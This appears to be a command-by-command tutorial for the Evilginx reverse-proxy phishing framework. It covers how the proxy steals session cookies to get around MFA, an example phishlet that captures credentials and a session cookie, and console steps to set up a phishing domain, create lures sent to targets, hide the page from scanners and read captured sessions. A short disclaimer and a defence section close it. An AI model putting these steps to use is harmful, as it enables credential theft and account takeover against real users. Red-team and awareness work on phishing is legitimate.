# Introduction

+ Evilginx is a reverse-proxy phishing framework. It shows a copy of a real login page and captures the session cookies and the credentials.
+ The victim logs in to the real service. Evilginx stays between the browser and the service and records the tokens.
+ A captured session cookie can let an attacker use the account without the password and without the second factor.
+ A **phishlet** is a YAML file. It defines the domains to proxy, the URLs to rewrite, and the cookies to capture.
+ Evilginx 3 is the current version. The commands are almost the same as in evilginx2.
+ Use Evilginx only in an authorized red team or a training lab.

# How it works

```
 Victim browser          Evilginx proxy           Real service
+-----------+           +-----------------+      +-------------+
| login     |  HTTPS    | phishlet        |      | login       |
| page      |---------->| rewrite links   |----->| server      |
| (clone)   |<----------| capture cookies |<-----|             |
+-----------+           +--------+--------+      +-------------+
                                 |
                                 v
                        lure URL + session log
```

+ The lure URL points to the Evilginx host. Evilginx shows the real login form through the proxy. The victim sees a valid certificate and a real login.
+ After the login, the service sends the session cookie. Evilginx records the cookie and sends the victim to the real site.
+ The attacker imports the cookie into a browser and gets the account. This is why a stolen cookie defeats MFA.

## Phishlet parts

```
name: 'example'
proxy_hosts:
  - { phish_sub: 'www', orig_sub: 'www', domain: 'example.com', session: true }
auth_tokens:
  - domain: '.example.com'
    keys: ['session_id']
    type: 'cookie'
credentials:
  username: { key: 'user', search: '(.*)', type: 'post' }
  password: { key: 'pass', search: '(.*)', type: 'post' }
```

+ `proxy_hosts` maps the fake host to the real host. `auth_tokens` lists the cookies to capture. `credentials` lists the form fields.
+ A login that uses a different host or a new cookie name needs a phishlet change.

# Commands

1. **Start Evilginx:**
```bash
$ evilginx -p ./phishlets
```
+ `-p` sets the phishlet directory. The console starts after the load.

2. **Set the domain and the external address:**
```text
: config domain example-phish.com
: config ipv4 external 203.0.113.7
```
+ The DNS A record of the domain, and of each phishlet hostname, must point to this address. Ports 80 and 443 must be open.

3. **Set the page for other visitors:**
```text
: config redirect_url https://example.com
: config unauth_url https://example.com
```

4. **Bind the phishlet to a hostname and enable it:**
```text
: phishlets hostname example login.example-phish.com
: phishlets enable example
```
+ Enable gets a Let's Encrypt certificate for the hostname. The certificate needs a public DNS name and port 80.

5. **Create a lure and read the URL:**
```text
: lures create example
: lures get-url 0
```
+ The lure ID is the number in the list. Send this URL to the target.

6. **Change the lure:**
```text
: lures edit 0 redirect_url https://example.com/home
: lures edit 0 pause 2
: lures
```

7. **Hide the phishlet from scanners:**
```text
: phishlets hide example
: phishlets unhide example
```

8. **Show the captured sessions:**
```text
: sessions
```

9. **Stop the server:**
+ Press `Ctrl+C`. The proxy stops.

## Options

+ `-p <dir>` — the phishlet directory. The default is `./phishlets`.
+ `config domain <name>` — the root domain for the lures.
+ `config ipv4 external <ip>` — the public address of the server.
+ `config redirect_url <url>` — the page for a visitor who does not use a lure.
+ `phishlets hide|unhide` — make the phishing page invisible or visible to a scanner.
+ `phishlets get-hosts` — show the `/etc/hosts` lines for a local test.
+ `proxy type socks5` — send the outbound traffic through a SOCKS5 proxy.
+ `blacklist unauth` — refuse connections that come from a scanner or an unapproved source.

## Notes

+ Build from `github.com/kgretzky/evilginx2` with Go. `make` gives the binary in `bin/`. Kali also has an `evilginx2` package, but it can be older than the source.
+ The domain must be yours. A certificate for a domain that you do not control fails.
+ A phishlet stops to capture when the service changes the cookie names. Update `auth_tokens` and test again.
+ Test with `phishlets get-hosts` and a local DNS entry before you use a public domain.
+ Check the console for `[err]` lines after each `phishlets enable`. A certificate error is the usual cause.
+ Do not test a real service without written permission. The capture of credentials and tokens is a criminal act without authorization.

## Defending against it

+ A login page on an unusual domain is a signal. Check the certificate and the age of the domain.
+ Bind a session to the address and the device where possible. A replay from a new address then fails.
+ A phishing-resistant factor (passkey or FIDO2) stops the cookie replay. A one-time code does not.
